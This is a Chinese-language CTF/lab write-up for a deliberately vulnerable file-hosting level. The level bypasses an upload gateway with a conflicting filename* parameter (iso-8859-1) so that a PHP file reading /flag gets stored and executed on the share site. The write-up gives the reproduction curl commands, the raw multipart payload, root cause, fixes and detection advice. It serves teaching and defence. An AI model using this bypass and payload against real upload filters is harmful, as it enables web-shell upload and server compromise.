# 第 11 关 · Lantern Cloud 文件托管（单容器）

## 1. 关卡信息

| 项 | 值 |
|---|---|
| 系统 | Lantern Cloud（对象存储与 CDN 控制台，按 Parse Dashboard 信息架构自建） |
| 栈 | Node.js 18（入口网关 + 入库服务）+ PHP 8.3.35 / Apache（分享站点运行时），同容器 |
| 镜像 | `upload-labs-next/lantern-11-single:1` |
| 端口 | 宿主 `127.0.0.1:18011 → 8080`（入口网关）；容器内应用 8090、入库 8081、站点 80 |
| 测试端口 | `LAB_PORT=18011` |
| flag | `/flag`，444 root；由 `LAB_FLAG` 注入 |
| 验收 | `bash systems/lantern-cloud/levels/11-file-hosting-singleContainer/checks/solve.sh` |
| 目录 | `systems/lantern-cloud/levels/11-file-hosting-singleContainer/` |

## 2. 环境与启动

```bash
cd upload-labs-next
LAB_PORT=18011 LAB_FLAG="flag{local_$(openssl rand -hex 16)}" \
  docker compose -f systems/lantern-cloud/levels/11-file-hosting-singleContainer/docker/docker-compose.yaml up -d --build
# 浏览器访问 http://127.0.0.1:18011/
docker compose -f systems/lantern-cloud/levels/11-file-hosting-singleContainer/docker/docker-compose.yaml down -v
```

本单镜像变体把原「应用容器 + 分享站点容器」合并为一个容器，构建上下文仍为 `systems/lantern-cloud`：

- `docker/entrypoint.sh` 依次拉起 `lab-edge-entrypoint`（注入 flag、启动 Apache）、`node /app/server.js`（应用，`PORT` 由 8080 改为 8090），最后前台运行 `docker/gateway.js`（入口网关，8080）。
- `docker/gateway.js` 只把 `/s-<id>/...` 转发给 Apache，其余请求交给应用 8090；分享页 `/s/<id>` 仍由应用处理。
- `EDGE_PUBLIC_URL=/`，应用生成的文件地址是相对路径 `/s-<id>/<文件名>`，浏览器经同一入口访问。
- Apache 文档根 `/var/www/html` 软链到 `/srv/sites`，应用发布目录与站点根目录在同一文件系统。

容器约束：仅绑定回环；`mem_limit` 512 MB、`cpus` 1、`no-new-privileges`。

自动化验收：

```bash
LAB_PORT=18011 bash systems/lantern-cloud/levels/11-file-hosting-singleContainer/checks/solve.sh
```

## 3. 业务链路

1. `GET /files` 创建文件夹（`f-1`…），控制台生成 `data/objects/f-N/`。
2. `POST /api/upload` 上传文件：入口网关先检查文件类型，通过后把原始请求体转发给容器内入库服务；入库服务按自己解析出的文件名落盘。
3. 文件夹详情页显示文件名、声明类型、大小、检查状态与入库时间。
4. `POST /api/publish/f-1` 把文件夹内容复制到 `/srv/sites/s-xxxx/`，生成分享站点；分享页给出 `/s-xxxx/<文件名>` 地址。
5. `GET /download/f-1/<文件名>` 始终以 `application/octet-stream` + attachment 返回原始字节，不执行。
6. 分享站点由真实 `php:8.3.35-apache` 提供，目录内 `.php` 会被执行。

正常玩家路径：创建文件夹 → 上传 PNG → 下载校验 → 发布 → 在分享站点打开图片。检查状态显示「已通过」。

## 4. 相关源码

- 入口网关策略检查：`../11-file-hosting/src/server.js` `gatewayScan()`
  - 关键分支：`filename*` 声明字符集不是 UTF-8 时，策略按未识别处理，使用普通 `filename` 作为检查对象。
- 入库文件名选择：`../11-file-hosting/src/server.js` `backendFilename()`，只要存在 `filename*` 就按其声明字符集解码并优先使用。
- 落盘：`../11-file-hosting/src/server.js` `ingest()`，直接使用解码后的 basename 写入 `data/objects/<fid>/`。
- 发布复制：`../11-file-hosting/src/server.js` `publish()`，把整个文件夹原样复制进站点根目录。
- 应用内双端口：网关 `:8080`（本变体改为 `:8090`）、入库 `:8081`（仅 `127.0.0.1`）。
- 单容器入口：本目录 `docker/gateway.js`、`docker/entrypoint.sh`、`docker/Dockerfile`。
- 站点运行时：`systems/lantern-cloud/edge/Dockerfile`、`edge/entrypoint.sh`。

共享外壳：`systems/lantern-cloud/shell/lantern.js`、`shell/assets/lantern.css`。界面证据见 `docs/evidence/parse-dashboard.md`。

## 5. 根因

同一份 `Content-Disposition` 被两个解析器按不同规则解读：

- 网关按 Go `mime.ParseMediaType` 语义，只解码 `us-ascii` / `utf-8` 的 `filename*`；`iso-8859-1` 被静默忽略，于是策略看到诱饵名 `photo.jpg` 并放行。
- 入库服务按 RFC 5987/7578 优先使用 `filename*`，把 `iso-8859-1''probe.php` 解码成 `probe.php` 落盘。
- 发布动作只复制文件，不再校验文件名；分享站点运行时执行 `.php`。

一句话：**网关的字符集分支让类型检查看到的文件名与入库实际落盘的文件名不一致，而发布动作把两者之间的差额原样复制到了可执行目录。**

## 6. 复现步骤

前置：已创建文件夹 `f-1`。

**正常上传**

```bash
curl -sS -o /dev/null -w '%{redirect_url}\n' \
  -F 'folder=f-1' -F 'file=@photo.png;type=image/png;filename=photo.png' \
  http://127.0.0.1:18011/api/upload
# http://127.0.0.1:18011/files/f-1?uploaded=1
```

**普通脚本名被拒绝**

```bash
printf '<?php echo 1; ?>\n' > probe.php
curl -sS -o /dev/null -w '%{http_code}\n' \
  -F 'folder=f-1' -F 'file=@probe.php;type=application/octet-stream;filename=probe.php' \
  http://127.0.0.1:18011/api/upload
# 403
```

**构造双文件名请求**

```
------lantern11i
Content-Disposition: form-data; name="folder"

f-1
------lantern11i
Content-Disposition: form-data; name="file"; filename="photo.jpg"; filename*=iso-8859-1''probe.php
Content-Type: image/jpeg

<?php echo file_get_contents('/flag'); ?>
------lantern11i--
```

用原始字节提交（测试里的 `python3` 片段生成 `star-iso.bin`）：

```bash
curl -sS -o /dev/null -w '%{redirect_url}\n' \
  -H 'Content-Type: multipart/form-data; boundary=----lantern11i' \
  --data-binary @star-iso.bin http://127.0.0.1:18011/api/upload
# http://127.0.0.1:18011/files/f-1?uploaded=1
```

**两端日志（同一容器 stdout）**

```
[gateway] field=file filename="photo.jpg" filename*=iso-8859-1''probe.php decision=allow note=charset-unsupported
[ingest] folder=f-1 stored name=probe.php bytes=...
```

**发布并访问分享站点**

```bash
curl -sS -o /dev/null -w '%{redirect_url}\n' -X POST http://127.0.0.1:18011/api/publish/f-1
# http://127.0.0.1:18011/s/s-xxxxxxxx
curl -sS "http://127.0.0.1:18011/s-xxxxxxxx/probe.php"
# flag{...}
```

**对照：托管下载不执行**

```bash
curl -sS http://127.0.0.1:18011/download/f-1/probe.php
# <?php echo file_get_contents('/flag'); ?>
```

## 7. flag 获取与验证

测试实测输出：

```
  ok   带字符集声明的文件被接受
  ok   入库文件名按扩展参数解码
  ok   入口日志记录声明文件名
  ok   入口日志记录字符集未被处理
  ok   入库日志记录实际落盘名
  ok   分享站点执行脚本并输出目标内容
  ok   托管下载返回原始内容
  ok   托管下载不执行脚本
```

分享站点返回 `<注入的 flag>`（测试注入值）。测试同时断言原始下载不含 flag。

## 8. 修复建议

1. 网关解码 `filename*` 不要依赖字符集白名单：对任何合法字符集都解码，并把 `filename` 与 `filename*` 两种读数都暴露给规则（Coraza 3.8.1 的做法），或者对声明非 UTF-8 的部件直接按严格错误拒绝。
2. 后端在落盘前做独立的扩展名允许清单，而不是只依赖上游检查；入库名统一改写为服务端生成的 ID，原始名只作为展示字段。
3. 发布前重新扫描目标目录，禁止把可执行扩展名复制进站点根目录；分享站点使用 `SetHandler default-handler` / `php_admin_flag engine off`，或改用纯静态对象存储域名。
4. 对 `Content-Disposition` 中重复参数、未知字符集记审计事件并拒绝，而不是静默回退。

## 9. 与真实来源的差异声明

- 机制依据是 Coraza 安全公告 [GHSA-3wr7-993q-jrff](https://github.com/corazawaf/coraza/security/advisories/GHSA-3wr7-993q-jrff) 与官方记录 [CVE-2026-114101](https://cveawg.mitre.org/api/cve/CVE-2026-114101)（Coraza < 3.8.1 受影响，3.8.1 修复），以及 [Coraza `internal/bodyprocessors/multipart.go`](https://raw.githubusercontent.com/corazawaf/coraza/main/internal/bodyprocessors/multipart.go)（2026-12-08 抓取）。CVE 描述与本关一致：Go 标准库只解码 `us-ascii`/`utf-8` 的 `filename*`，攻击者用 `filename*=iso-8859-1''shell.php` 让 `FILES` 规则只看到诱饵名，而后端按 RFC 5987 使用真实名。
- 本关没有运行 Coraza 3.8.0 本体，也没有使用 ModSecurity/CRS 规则；入口网关是按其语义固定复刻的 Node 解析器，解析顺序和字符集分支写在源码与测试里。不是「Coraza 二进制复现」。
- 入库端的「`filename*` 优先且接受任意字符集」用 busboy 1.6.0 实测校准：`filename="a.jpg"; filename*=iso-8859-1''shell.php` 解析结果为 `shell.php`（见原关施工记录）。
- 分享站点是真实 PHP 8.3.35/Apache，执行行为真实。
- **部署差异**：原关为应用容器 + 站点容器、共享命名卷；本变体合并为单容器（Apache 80 + Node 应用 8090 + 入口 8080），业务链路与共享目录语义保持不变。运行应用的是 Debian 软件源的 Node.js 18，而原关为 Node 22；应用只用内置模块，解析逻辑未变，本变体已重新实测。
- 界面按 Parse Dashboard `alpha` 源码的侧栏/表头/斑马纹布局自建；没有取得真实后台截图，不称截图复刻。商标与官方文案未复制。

## 10. 检测与防御视角

- 审计日志应同时记录 `filename` 与 `filename*` 的原始值和解析值；两者不等即高风险事件。
- 网关与后端对同一部件的文件名读数不一致，是可检测的稳定信号：把「网关看到的名字」和「入库落盘名」做一致性校验。
- 监测发布目录中新出现的脚本扩展名；对共享托管根目录禁用 PHP 执行是兜底控制。
- 该链路的利用需要上传 + 发布两个业务动作，审计时把「发布」事件与「入库」文件名关联检查比只看上传接口更有效。
